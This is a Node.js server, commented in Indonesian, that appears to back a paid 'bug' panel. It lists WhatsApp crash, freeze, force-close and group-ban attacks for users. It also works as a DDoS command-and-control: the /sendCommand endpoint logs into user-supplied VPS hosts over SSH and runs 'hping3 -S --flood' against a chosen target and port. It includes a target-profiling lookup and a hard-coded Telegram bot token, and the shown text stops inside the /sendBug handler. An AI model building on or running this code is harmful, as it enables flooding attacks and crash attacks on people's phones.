const telegramConfig = require('./telegram.json');
const originalStdoutWrite = process.stdout.write.bind(process.stdout);
const originalStderrWrite = process.stderr.write.bind(process.stderr);
process.on('SIGINT', () => {
  console.log('[🛑 SIGINT] Server dihentikan manual.');
  process.exit(0);
});

process.stdout.write = (chunk, encoding, callback) => {
  if (typeof chunk === 'string' && (
    chunk.includes('Closing stale open session') ||
    chunk.includes('Closing session') ||
    chunk.includes('Failed to decrypt message') ||
    chunk.includes('Session error') ||
    chunk.includes('Closing open session') ||
    chunk.includes('Removing old closed'))
  ) return true;
  return originalStdoutWrite(chunk, encoding, callback);
};
process.stderr.write = (chunk, encoding, callback) => {
  if (typeof chunk === 'string' && (
    chunk.includes('Closing stale open session') ||
    chunk.includes('Closing session:') ||
    chunk.includes('Failed to decrypt message') ||
    chunk.includes('Session error:') ||
    chunk.includes('Closing open session') ||
    chunk.includes('Removing old closed'))
  ) return true;
  return originalStderrWrite(chunk, encoding, callback);
};

const safeExit = process.exit;
const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateWAMessageContent,
    generateWAMessage,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    MediaType,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReconnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    makeChatsSocket,
    generateProfilePicture,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisconnectReason,
    WASocket,
    encodeWAMessage,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestWaWebVersion,
    templateMessage,
    fetchLatestBaileysVersion,
    InteractiveMessage,    
    Header,
    viewOnceMessage,
    groupStatusMentionMessage,
} = require('@whiskeysockets/baileys');
const express = require("express");
const readline = require("readline");
const crypto = require("crypto");
const app = express();

// FIX: Global CORS untuk semua HTTP requests
app.use(function(req, res, next) {
  res.header('Access-Control-Allow-Origin', '*');
  res.header('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE, OPTIONS');
  res.header('Access-Control-Allow-Headers', 'Content-Type, Authorization, x-api-key');
  if (req.method === 'OPTIONS') return res.sendStatus(200);
  next();
});

// FIX: Body parser untuk JSON dan URL-encoded
app.use(require('express').json({ limit: '10mb' }));
app.use(require('express').urlencoded({ extended: true, limit: '10mb' }));
const TelegramBot = require("node-telegram-bot-api");
const fs = require("fs");
const fsPromises = require('fs').promises;
const path = require('path');
const pino = require('pino');
const P = require('pino')
const axios = require('axios')
const vm = require('vm')
const os = require('os');
const WebSocket = require('ws');
const http = require('http');
const server = http.createServer(app);
const wss = new WebSocket.Server({ server });
let wsClients = {};
const { Client } = require('ssh2');
const DB_PATH = "./database.json";
const SESSION_PATH = path.join(__dirname, "permenmd");
const qrCodes = {};
let activeKeys = {};
const KEY_FILE = path.join(__dirname, 'keyList.json');
const bugs = [
  { bug_id: "fceh", bug_name: "[𝗙𝗢𝗥𝗖𝗟𝗢𝗦𝗘 𝗪𝗛𝗔𝗧𝗦𝗔𝗣𝗣]" },
  { bug_id: "fcehjir", bug_name: "[𝗙𝗢𝗥𝗖𝗟𝗢𝗦𝗘 𝗪𝗛𝗔𝗧𝗦𝗔𝗣𝗣 V2]" },
  { bug_id: "lockchet", bug_name: "[𝗟𝗢𝗖𝗞 𝗖𝗛𝗔𝗧 𝗫 𝗕𝗟𝗔𝗡𝗞]" },
  { bug_id: "delayhard", bug_name: "[𝗗𝗘𝗟𝗔𝗬 𝗜𝗡𝗩𝗜𝗦𝗜𝗕𝗟𝗘]" },
  { bug_id: "killandroid", bug_name: "[𝗕𝗟𝗔𝗡𝗞 𝗔𝗡𝗗𝗥𝗢𝗜𝗗 ]" },
  { bug_id: "crashhard", bug_name: "[𝗖𝗥𝗔𝗦𝗛 𝗛𝗔𝗥𝗗]" },
  { bug_id: "crashjir", bug_name: "[𝗖𝗥𝗔𝗦𝗛 𝗦𝗜𝗦𝗧𝗘𝗠]" },
  { bug_id: "crashui", bug_name: "[𝗖𝗥𝗔𝗦𝗛 𝗨𝗜]" },
  { bug_id: "frezer", bug_name: "[𝗙𝗥𝗘𝗘𝗭𝗘 𝗖𝗛𝗔𝗧 𝗟𝗔𝗚]" },
  { bug_id: "lockgbjir", bug_name: "[BANNED GB!!]" },
  { bug_id: "lock_group", bug_name: "[BAN GBV2]" },
  { bug_id: "roid_group", bug_namr: "[GANGGU GB]" },
];
let cncActive = true;
let vpsList = [];
let vpsConnections = {}
const VPS_FILE = 'vps.json';
let sikmanuk = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
fs.watchFile("keyList.json", () => {
  console.log("[📂] keyList.json changed, reloading...");
  sikmanuk = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
});

function sanitize(input) {
  return String(input)
    .replace(/[<>]/g, '')
    .replace(/[\r\n]/g, ' ')
    .slice(0, 250);
}

// ═══════════════════════════════════════════════════════════════════
// TELEGRAM CONFIG — GANTI 3 NILAI INI SESUAI KEBUTUHANMU
// ═══════════════════════════════════════════════════════════════════
const TG_TOKEN      = "8868224235:AAFooNj_H4BIkvZ9hAMf7JnNn_H44zcMKJc";
const TG_MAIN_GROUP = "-1004493305776";   // ← ID group utama (WAJIB)
const TG_GROUP2     = "-1004493305776";                  // ← ID group ke-2 (kosongkan jika tidak pakai)
// ═══════════════════════════════════════════════════════════════════

const TOKEN = TG_TOKEN;
const bot = new TelegramBot(TOKEN, { polling: true });

bot.on('polling_error', (err) => {
  console.error('[TG POLL ERROR]', err.code || '', err.message);
});
bot.on('error', (err) => {
  console.error('[TG ERROR]', err.message);
});

// escMd: return plain string (notif dikirim tanpa Markdown)
function escMd(str) {
  return String(str == null ? '' : str);
}

// stripMd: hapus karakter markdown
function stripMd(str) {
  return String(str == null ? '' : str).replace(/[*_`\[\]~>#]/g, '');
}

// Helper baca telegram.json (untuk bot command ownerList dll)
function readTelegramConfig() {
  try { return JSON.parse(fs.readFileSync(path.join(__dirname, 'telegram.json'), 'utf8')); }
  catch(e) { console.error('[TG CONFIG ERROR]', e.message); return {}; }
}

// ────────────────────────────────────────────────────────────────
// sendTelegramNotif — kirim notif plain text via axios langsung
// TIDAK pakai Markdown agar 100% tidak error karakter spesial
// ────────────────────────────────────────────────────────────────
async function sendTelegramNotif(pesan, parseMode = 'Markdown') {
  // Deduplicate group ID
  const semuaTarget = [...new Set(
    [TG_MAIN_GROUP, TG_GROUP2].filter(id => id && String(id).trim() !== '')
  )];

  if (semuaTarget.length === 0) {
    console.error('[NOTIF ❌] Tidak ada Group ID yang dikonfigurasi!');
    return;
  }

  const pesanStr = String(pesan);

  for (const chatId of semuaTarget) {
    let berhasil = false;

    // Coba kirim dengan Markdown dulu
    try {
      const payload = {
        chat_id: String(chatId).trim(),
        text: pesanStr,
        disable_web_page_preview: true
      };
      if (parseMode) payload.parse_mode = parseMode;

      const resp = await axios.post(
        `https://api.telegram.org/bot${TG_TOKEN}/sendMessage`,
        payload,
        { timeout: 15000 }
      );
      if (resp.data && resp.data.ok) {
        console.log(`[NOTIF ✅] Terkirim ke ${chatId}`);
        berhasil = true;
      }
    } catch (err) {
      // Kalau Markdown gagal (karakter spesial), fallback ke plain text
      console.warn(`[NOTIF ⚠️] Markdown gagal ke ${chatId}, coba plain text...`);
    }

    // Fallback plain text kalau Markdown error
    if (!berhasil) {
      try {
        const pesanBersih = pesanStr.replace(/[*_`\[\]~>#]/g, '');
        const resp2 = await axios.post(
          `https://api.telegram.org/bot${TG_TOKEN}/sendMessage`,
          {
            chat_id: String(chatId).trim(),
            text: pesanBersih,
            disable_web_page_preview: true
          },
          { timeout: 15000 }
        );
        if (resp2.data && resp2.data.ok) {
          console.log(`[NOTIF ✅] Terkirim plain text ke ${chatId}`);
        } else {
          console.error(`[NOTIF ❌] Gagal ke ${chatId}: ${resp2.data && resp2.data.description}`);
        }
      } catch (err2) {
        console.error(`[NOTIF ❌] Error kirim ke ${chatId}: ${err2.message}`);
      }
    }
  }
}

async function appendLogAsync(filePath, data) {
  try {
    if (fs.existsSync(filePath)) {
      const stats = fs.statSync(filePath);
      if (stats.size > 5 * 1024 * 1024) {
        fs.writeFileSync(filePath, '');
      }
    }
    await fsPromises.appendFile(filePath, data);
  } catch (err) {
    console.error(`[❌ LOG ERROR] Gagal menulis log: ${err.message}`);
  }
}


const LOGS_DIR = path.join(__dirname, 'user_logs');

function hapusIsiUserLogs() {
  if (!fs.existsSync(LOGS_DIR)) {
    console.log("[AUTOCLEAN LOGS] Folder tidak ditemukan");
    return;
  }

  const files = fs.readdirSync(LOGS_DIR);

  for (const file of files) {
    const filePath = path.join(LOGS_DIR, file);
    fs.rmSync(filePath, { recursive: true, force: true });
  }

  console.log("[AUTOCLEAN LOGS] Isi folder berhasil dihapus");
}

if (!fs.existsSync(LOGS_DIR)) {
  fs.mkdirSync(LOGS_DIR, { recursive: true });
  console.log("[LOGS] Folder 'user_logs' dibuat.");
}

function saveUserLog(username, type, title, description) {
  try {
    const userLogPath = path.join(LOGS_DIR, `${username}.json`);
    let logs = [];

    if (fs.existsSync(userLogPath)) {
      logs = JSON.parse(fs.readFileSync(userLogPath, 'utf8'));
    }

    logs.push({
      type: type,
      title: title,
      description: description,
      timestamp: Date.now()
    });

    fs.writeFileSync(userLogPath, JSON.stringify(logs, null, 2));
    console.log(`[LOGS] Activity saved for ${username}: ${type}`);
  } catch (err) {
    console.error(`[LOGS] Gagal simpan log ${username}:`, err.message);
  }
}

// FIX: Server-side heartbeat to detect dead connections
const heartbeatInterval = setInterval(function() {
  wss.clients.forEach(function(ws) {
    if (ws.isAlive === false) {
      console.log('[WS] Dead connection terminated');
      return ws.terminate();
    }
    ws.isAlive = false;
    try { ws.ping(); } catch(_) {}
  });
}, 30000); // check every 30 seconds

wss.on('close', function() {
  clearInterval(heartbeatInterval);
});

wss.on('connection', function (ws, req) {
  let username;

  // FIX: Set WS timeout dan error handling
  ws.isAlive = true;
  ws.on('pong', function() { ws.isAlive = true; });

  ws.on('message', function (msg) {
    try {
      const data = JSON.parse(msg);

      if (data.type === 'sessionCheck') {
        const sessionList = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
        const user = sessionList.find(e => e.sessionKey === data.key);

        if (!user) {
          ws.send(JSON.stringify({
            type: "forceLogout",
            reason: "Invalid key"
          }));
          return ws.close();
        }

        if (user.androidId !== data.androidId) {
          ws.send(JSON.stringify({
            type: "forceLogout",
            reason: "Another device has logged in"
          }));
          return ws.close();
        }
      }

      if (data.type === 'validate') {
        const session = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
        const validKey = session.find(e => e.sessionKey === data.key);

        if (!validKey) {
          ws.send(JSON.stringify({
            type: "myInfo",
            valid: false,
            reason: "keyInvalid"
          }));
          return ws.close();
        }

        const validUsername = validKey.username;
        // FIX: Selalu kirim myInfo valid=true jika sessionKey cocok, abaikan androidId mismatch
        ws.send(JSON.stringify({
          type: "myInfo",
          valid: true,
          username: validUsername,
          androidId: validKey.androidId,
          role: validKey.role || "member"
        }));

        // FIX: Masukkan ke wsClients agar onlineUsers terhitung dengan benar
        if (validUsername) {
          username = validUsername;
          wsClients[username] = ws;
          // Broadcast onlineCount ke semua client
          const onlineCount = Object.keys(wsClients).length;
          wss.clients.forEach(function(client) {
            if (client.readyState === 1) {
              client.send(JSON.stringify({ type: 'onlineCount', count: onlineCount }));
            }
          });
          // FIX: Langsung kirim stats ke client baru agar totalUsers & onlineUsers langsung muncul
          try {
            const db = JSON.parse(require('fs').readFileSync(require('path').join(__dirname, 'database.json'), 'utf8'));
            ws.send(JSON.stringify({
              type: 'stats',
              totalUsers: db.length,
              onlineUsers: onlineCount
            }));
          } catch(e) {}
        }

        const validateInterval = setInterval(() => {
          const session = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
          const validKey = session.find(e => e.sessionKey === data.key)
          const validId = session.find(e => e.androidId === data.androidId)

          if (!validKey) {
            clearInterval(validateInterval);
            ws.send(JSON.stringify({
              type: "myInfo",
              valid: false,
              reason: "keyInvalid"
            }));
            return ws.close();
          }

          if (!validId) {
            clearInterval(validateInterval);
            ws.send(JSON.stringify({
              type: "myInfo",
              valid: false,
              reason: "androidIdMismatch"
            }));
            return ws.close();
          }

        }, 10000);
        ws.on('close', () => clearInterval(validateInterval));
      }
      if (data.type === 'auth') {
        username = getUserByKey(data.key);
        console.log('[AUTH] username:', username, 'key:', data.key);
        // FIX: Do NOT close on auth failure — just log warning, allow retry
        if (!username) {
          console.warn('[AUTH] Key not found in keyList:', data.key);
          ws.send(JSON.stringify({ type: 'authFailed', reason: 'Key tidak valid' }));
          return;
        }
        wsClients[username] = ws;
        // FIX: Include role and extra info in authOk response
        const authUserRole = loadKeyList().find(k => k.key === data.key || k.sessionKey === data.key);
        ws.send(JSON.stringify({
          type: 'authOk',
          username,
          role: (authUserRole && authUserRole.role) ? authUserRole.role : 'member'
        }));

        // FIX: Broadcast online count to all clients after new auth
        const onlineCount = Object.keys(wsClients).length;
        wss.clients.forEach(function(client) {
          if (client.readyState === 1) {
            client.send(JSON.stringify({ type: 'onlineCount', count: onlineCount }));
          }
        });
      }

      // ── PING/PONG keepalive ──────────────────────────────────────────────
      if (data.type === 'ping') {
        try { ws.send(JSON.stringify({ type: 'pong' })); } catch(_) {}
        return;
      }

      // ── GET ALL USERS ────────────────────────────────────────────────────
      if (data.type === 'getUsers') {
        try {
          const userMap = {};

          // Add from database first (with role info)
          try {
            const db = JSON.parse(fs.readFileSync(DB_PATH, 'utf8'));
            db.forEach(function(u) {
              if (u.username) {
                userMap[u.username] = { username: u.username, role: u.role || 'member' };
              }
            });
          } catch(dbErr) {
            console.warn('[getUsers] DB read error (non-fatal):', dbErr.message);
          }

          // Add from keyList — may have users not yet in db
          try {
            const keyListRaw = loadKeyList();
            keyListRaw.forEach(function(k) {
              if (k.username) {
                if (!userMap[k.username]) {
                  userMap[k.username] = { username: k.username, role: k.role || 'member' };
                } else if (k.role && userMap[k.username].role === 'member') {
                  // Update role from keyList if more specific
                  userMap[k.username].role = k.role;
                }
              }
            });
          } catch(klErr) {
            console.warn('[getUsers] KeyList read error (non-fatal):', klErr.message);
          }

          const users = Object.values(userMap);
          ws.send(JSON.stringify({ type: 'userList', users: users }));
          console.log('[getUsers] Sent', users.length, 'users to', username);
        } catch(e) {
          console.error('[getUsers] Error:', e.message);
          ws.send(JSON.stringify({ type: 'userList', users: [] }));
        }
      }

      // ── STATS ────────────────────────────────────────────────────────────
      if (data.type === 'stats') {
        try {
          const db = JSON.parse(fs.readFileSync(DB_PATH, 'utf8'));
          // FIX: onlineUsers = jumlah WS client yang benar-benar terkoneksi saat ini
          const onlineUsers = Object.keys(wsClients).length;
          ws.send(JSON.stringify({
            type: 'stats',
            totalUsers: db.length,
            onlineUsers: onlineUsers
          }));
        } catch(e) {
          ws.send(JSON.stringify({ type: 'stats', totalUsers: 0, onlineUsers: 0 }));
        }
      }

    } catch (e) {
      console.error("WS error:", e.message);
    }
  });

  ws.on('close', () => {
    if (username && wsClients[username]) {
      delete wsClients[username];
      // FIX: Broadcast updated online count after disconnect
      const onlineCount = Object.keys(wsClients).length;
      wss.clients.forEach(function(client) {
        if (client.readyState === 1) {
          client.send(JSON.stringify({ type: 'onlineCount', count: onlineCount }));
        }
      });
      console.log('[WS] Disconnected:', username, '| Online:', onlineCount);
    }
  });
});

const wsPort = 4406;
// server.listen is called once at the bottom - do not double-listen here

const PORT = 4406;

app.use(express.urlencoded({ extended: false }));
app.use(express.json());

const rateLimitMap = {};
function rateLimiter(req, res, next) {
  const key = (req.query && req.query.key) || (req.body && req.body.key) || null;
  if (!key) return next();

  const now = Date.now();
  if (!rateLimitMap[key]) rateLimitMap[key] = [];

  rateLimitMap[key] = rateLimitMap[key].filter(ts => now - ts < 1000);
  rateLimitMap[key].push(now);

  if (rateLimitMap[key].length > 2) {
    const db = loadDatabase();
    const user = db.find(u => u.username === (activeKeys[key]?.username || "unknown"));
    console.warn(`[🚫 RATE LIMIT] Token '${key}' (${user?.username || 'unknown'}) melebihi batas 20 req/detik.`);

    return res.status(429).json({
      valid: false,
      rateLimit: true,
      message: "Terlalu banyak permintaan! Maksimal 20 request per detik.",
    });
  }

  next();
}

app.use(rateLimiter);

app.use((req, res, next) => {
  res.header("Access-Control-Allow-Origin", "*");
  res.header("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  res.header("Access-Control-Allow-Headers", "Content-Type");
  next();
});

if (fs.existsSync(KEY_FILE)) {
  try {
    const rawData = fs.readFileSync(KEY_FILE, 'utf8');
    const parsed = JSON.parse(rawData);

    for (const user of parsed) {
      // FIX: Support both sessionKey and key fields, lastLogin is optional
      const keyVal = user.sessionKey || user.key;
      if (keyVal && user.username) {
        const created = user.lastLogin ? new Date(user.lastLogin).getTime() : Date.now();
        const expires = created + (365 * 24 * 60 * 60 * 1000); // 1 year default

        activeKeys[keyVal] = {
          username: user.username,
          role: user.role || 'member',
          created,
          expires,
        };
        // Also map sessionKey if different from key
        if (user.sessionKey && user.key && user.sessionKey !== user.key) {
          activeKeys[user.key] = activeKeys[keyVal];
        }
      }
    }

    console.log("✅ activeKeys loaded from keyList.json:", Object.keys(activeKeys).length, "keys");
  } catch (err) {
    console.error("❌ Failed to load keyList.json:", err.message);
  }
}

function connectToAllVPS() {
  if (!cncActive) return;

  console.log("🔄 Connecting to all VPS servers...");

  for (const vps of vpsList) {
    if (vpsConnections[vps.host]) {
      console.log(`✅ Already connected to ${vps.host}`);
      continue;
    }

    const conn = new Client();

    conn.on('ready', () => {
      if (!cncActive) {
        conn.end();
        return;
      }

      console.log(`✅ Connected to VPS: ${vps.host}`);
      vpsConnections[vps.host] = conn;

      conn.on('close', () => {
        console.log(`🔌 Disconnected: ${vps.host}`);
        delete vpsConnections[vps.host];

        if (cncActive) {
          console.log(`🔁 Reconnecting to ${vps.host} in 5s...`);
          setTimeout(connectToAllVPS, 5000);
        }
      });
    });

    conn.on('error', (err) => {
      console.log(`❌ Failed to connect to ${vps.host}: ${err.message}`);
    });

    conn.connect({
      host: vps.host,
      username: vps.username,
      password: vps.password,
      readyTimeout: 5000
    });
  }
}

function disconnectAllVPS() {
  console.log("🛑 Disconnecting all VPS connections...");
  cncActive = false;

  for (const host in vpsConnections) {
    vpsConnections[host].end();
    delete vpsConnections[host];
  }
}

if (fs.existsSync(VPS_FILE)) {
  vpsList = JSON.parse(fs.readFileSync(VPS_FILE, 'utf8'));
  console.log("📥 VPS list loaded.");
  connectToAllVPS();
}

fs.watch(VPS_FILE, () => {
  try {
    vpsList = JSON.parse(fs.readFileSync(VPS_FILE, 'utf8'));
    console.log("🔄 VPS list updated.");
    connectToAllVPS();
  } catch (e) {
    console.error("❌ Failed to update VPS list:", e.message);
  }
});

function getUserByKey(key) {
  try {
    const keyInfo = activeKeys[key] || loadKeyList().find(k => k.key === key || k.sessionKey === key);
    if (!keyInfo || !keyInfo.username) return null;
    // Cache key info for performance
    if (!activeKeys[key]) {
      activeKeys[key] = {
        username: keyInfo.username,
        role: keyInfo.role || 'member',
        created: Date.now(),
        expires: Date.now() + (365 * 24 * 60 * 60 * 1000),
      };
    }
    // FIX: Accept user if found in keyList with valid username
    // No strict DB check — user may exist in keyList but not yet in database.json
    return keyInfo.username;
  } catch(e) {
    console.error('[getUserByKey] Error:', e.message);
    return null;
  }
}

function getUserObjectByKey(key) {
  try {
    const keyInfo = activeKeys[key] || loadKeyList().find(k => k.key === key || k.sessionKey === key);
    if (!keyInfo || !keyInfo.username) return null;
    if (!activeKeys[key]) {
      activeKeys[key] = {
        username: keyInfo.username,
        role: keyInfo.role || 'member',
        created: Date.now(),
        expires: Date.now() + (365 * 24 * 60 * 60 * 1000),
      };
    }
    // Also try to enrich with database.json data
    try {
      const db = JSON.parse(fs.existsSync('./database.json') ? fs.readFileSync('./database.json','utf8')||'[]' : '[]');
      const dbUser = db.find(u => u.username === keyInfo.username);
      if (dbUser) {
        return {
          username: dbUser.username,
          role: (dbUser.role || keyInfo.role || 'member').toLowerCase(),
          pairId: dbUser.pairId || null,
        };
      }
    } catch(_) {}
    return {
      username: keyInfo.username,
      role: (keyInfo.role || 'member').toLowerCase(),
      pairId: null,
    };
  } catch(e) {
    console.error('[getUserObjectByKey] Error:', e.message);
    return null;
  }
}

app.get("/myServer", (req, res) => {
  const key = req.query.key;
  const username = getUserByKey(key);
  if (!username) return res.status(401).json({ error: "Invalid session key" });

  const userVPS = vpsList.filter(vps => vps.owner === username);
  res.json(userVPS);
});

app.post("/addServer", (req, res) => {
  const { key, host, username: sshUser, password } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });

  if (!host || !sshUser || !password) return res.status(400).json({ error: "Missing fields" });

  const newVPS = { host, username: sshUser, password, owner };
  vpsList.push(newVPS);
  fs.writeFileSync(VPS_FILE, JSON.stringify(vpsList, null, 2));
  res.json({ success: true, message: "VPS added" });
});

app.post("/delServer", (req, res) => {
  const { key, host } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });

  const before = vpsList.length;
  vpsList = vpsList.filter(vps => !(vps.host === host && vps.owner === owner));
  fs.writeFileSync(VPS_FILE, JSON.stringify(vpsList, null, 2));

  const deleted = before !== vpsList.length;
  res.json({ success: deleted, message: deleted ? "VPS deleted" : "VPS not found" });
});

app.post("/sendCommand", (req, res) => {
  const { key, target, port, duration } = req.body;
  const owner = getUserByKey(key);
  if (!owner) return res.status(401).json({ error: "Invalid session key" });

  if (!target || !port || !duration) return res.status(400).json({ error: "Missing fields" });

  const userVPS = vpsList.filter(vps => vps.owner === owner);
  if (userVPS.length === 0) return res.status(400).json({ error: "No VPS available for this user" });

  for (const vps of userVPS) {
    const conn = vpsConnections[vps.host];
    if (!conn) {
      console.log(`❌ Not connected to ${vps.host}`);
      continue;
    }

    const command = `screen -dmS hping3 -S --flood ${target} -p ${port}`;
    const killCmd = `sleep ${duration}; pkill screen`;

    conn.exec(`${command} && ${killCmd}`, (err, stream) => {
      if (err) return console.error(`❌ Exec error on ${vps.host}:`, err.message);
      stream.on('close', (code, signal) => {
        console.log(`✅ Command done on ${vps.host} (code: ${code})`);
      });
    });
  }

  res.json({ success: true, message: `Command sent to ${userVPS.length} VPS` });
});

function loadDatabase() {
  if (!fs.existsSync(DB_PATH)) {
    fs.writeFileSync(DB_PATH, JSON.stringify([]));
    console.log("[🗃️ DB] Database baru dibuat.");
  }
  const data = JSON.parse(fs.readFileSync(DB_PATH));
  return data;
}

function saveDatabase(data) {
  fs.writeFileSync(DB_PATH, JSON.stringify(data, null, 2));
}

function generateKey() {
  const key = crypto.randomBytes(8).toString("hex");
  console.log("[🔑 GEN] Key baru dibuat:", key);
  return key;
}

function isExpired(user) {
  const expired = new Date(user.expiredDate) < new Date();
  console.log(`[⏳ EXP] ${user.username} expired:`, expired);
  return expired;
}

app.get("/getInfo", async (req, res) => {
  const { key, number } = req.query;
  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.json({ valid: false });

  const bizKeys = Object.keys(biz);
  if (!bizKeys.length) return res.json({ valid: false, message: "No connection" });

  const sock = biz[bizKeys[Math.floor(Math.random() * bizKeys.length)]];
  const jid = number.includes("@") ? number : number + "@s.whatsapp.net";

  try {
    const ppUrl = await sock.profilePictureUrl(jid, 'image').catch(() => null);
    const statusObj = await sock.fetchStatus(jid).catch(() => null);
    const check = await sock.onWhatsApp(number).catch(() => []);
    const info = check[0] || {};

    return res.json({
      valid: true,
      number: number,
      photo: ppUrl || "https://static.vecteezy.com/system/resources/previews/009/292/244/non_2x/default-avatar-icon-of-social-media-user-vector.jpg",
      bio: statusObj?.status || "No bio",
      online: !!statusObj?.lastSeen,
      type: info.biz ? "business" : "personal"
    });
  } catch (err) {
    console.warn("[❌ GETINFO ERROR]", err.message);
    return res.json({ valid: false, message: "Query failed" });
  }
});

const KEY_LIST_FILE = path.join(__dirname, 'keyList.json');

function loadKeyList() {
  try {
    return JSON.parse(fs.readFileSync(KEY_LIST_FILE, 'utf8'));
  } catch {
    return [];
  }
}

function saveKeyList(list) {
  fs.writeFileSync(KEY_LIST_FILE, JSON.stringify(list, null, 2));
}

function recordKey({ username, key, role, ip, androidId }) {
  const list = loadKeyList();
  const stamp = new Date().toISOString();
  const idx = list.findIndex(e => e.username === username);

  if (idx !== -1) {
    list[idx] = { username, lastLogin: stamp, sessionKey: key, ipAddress: ip, androidId };
  } else {
    list.push({ username, lastLogin: stamp, sessionKey: key, ipAddress: ip, androidId });
  }

  saveKeyList(list);
}

const news = [
    {
      image: "https://cdn.phototourl.com/member/2026-09-24-3a4fb2eb-a885-41f0-91c9-0de9469d34ed.png",
      title: "Suraxx Project",
      desc: "𝗖𝗥𝗘𝗗𝗜𝗧 𝗕𝗬 @rapzzid"
    },
    {
      image: "https://cdn.phototourl.com/member/2026-09-24-3a4fb2eb-a885-41f0-91c9-0de9469d34ed.png",
      title: "𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡",
      desc: "Join channel @Suraxx_information"
    }
  ];

app.get("/getMyActivity", (req, res) => {
  const { key } = req.query;

  const keyInfo = activeKeys[key] || loadKeyList().find(k=>k.key===key||k.sessionKey===key);
  if (!keyInfo) return res.status(401).json({ valid: false, message: "Invalid session key" });

  const username = keyInfo.username;
  const userLogPath = path.join(LOGS_DIR, `${username}.json`);

  try {
    if (!fs.existsSync(userLogPath)) {
      return res.json({ valid: true, activities: [] });
    }

    const logs = JSON.parse(fs.readFileSync(userLogPath, 'utf8'));

    logs.sort((a, b) => b.timestamp - a.timestamp);

    return res.json({ valid: true, activities: logs });
  } catch (err) {
    console.error("[GET LOGS ERROR]", err.message);
    return res.status(500).json({ valid: false, message: "Gagal mengambil log" });
  }
});

app.post("/validate", (req, res) => {
  const { username, password, version, androidId } = req.body;

  if (!androidId) {
    return res.json({ valid: false, message: "androidId required" });
  }

  const db = loadDatabase();
  const user = db.find(u => u.username === username && u.password === password);

  if (!user) return res.json({ valid: false });

  if (isExpired(user)) {
    return res.json({ valid: true, expired: true });
  }

  const keyList = loadKeyList();
  const existingSession = keyList.find(e => e.username === username);

  if (existingSession) {
    const oldAndroid = existingSession.androidId;
    const newAndroid = androidId;

    if (oldAndroid !== newAndroid) {
      console.log(`🚫 LOGIN DITOLAK: ${username} | Device Lama: ${oldAndroid} | Device Baru: ${newAndroid}`);

      return res.json({
        valid: false,
        message: "Akun ini sedang login di perangkat lain. Silakan logout terlebih dahulu di perangkat lama."
      });
    }
  }

  const key = generateKey();
  activeKeys[key] = {
    username,
    created: Date.now(),
    expires: Date.now() + 10 * 60 * 1000,
  };

  recordKey({
    username,
    key,
    role: user.role || 'member',
    ip: req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip,
    androidId,
  });

  saveUserLog(
    username,
    "login",
    "Login Berhasil",
    `IP: ${req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip} | Device: ${androidId}`
  );

  return res.json({
    valid: true,
    expired: false,
    key,
    expiredDate: user.expiredDate,
    role: user.role || "member",
    listBug: bugs,
    news
  });
});

app.get("/myInfo", (req, res) => {
  const { username, password, androidId, key } = req.query;
  console.log("[ℹ️ INFO] Fetching info for:", username);

  const db = loadDatabase();
  const user = db.find(u => u.username === username && u.password === password);
  const keyList = loadKeyList();
  const userKey = keyList.find(k => k.username === username);
  console.log(userKey)

  if (!userKey) {
    console.log("[❌ KEY] Invalid or missing session key.");
    return res.json({ valid: false, reason: "session" });
  }

  if (userKey.androidId !== androidId) {
    console.log("[⚠️ DEVICE] Device mismatch:", userKey.androidId, "!=", androidId);
    return res.json({ valid: false, reason: "device" });
  }

  if (!user) {
    console.log("[❌ INFO] User not found.");
    return res.json({ valid: false });
  }

  if (isExpired(user)) {
    console.log("[⚠️ INFO] User expired.");
    return res.json({ valid: true, expired: true });
  }

  recordKey({
    username,
    key,
    role: user.role || 'member',
    ip: req.headers['x-forwarded-for']?.split(',')[0]?.trim() || req.ip,
    androidId
  });

  console.log("[✅ INFO] Info dikirim untuk:", username);

  return res.json({
    valid: true,
    expired: false,
    key,
    username: user.username,
    password: "******",
    expiredDate: user.expiredDate,
    role: user.role || "member",
    listBug: bugs,
    news: news
  });
});

app.post("/changepass", (req, res) => {
  const { username, oldPass, newPass } = req.body;
  if (!username || !oldPass || !newPass) {
    return res.json({ success: false, message: "Incomplete data" });
  }

  const db = loadDatabase();
  const idx = db.findIndex(u => u.username === username && u.password === oldPass);
  if (idx === -1) {
    return res.json({ success: false, message: "Invalid credentials" });
  }

  db[idx].password = newPass;
  saveDatabase(db);

  return res.json({ success: true, message: "Password updated successfully" });
});

app.get("/sendBug", async (req, res) => {
  const { key, bug } = req.query;
  let { target } = req.query;
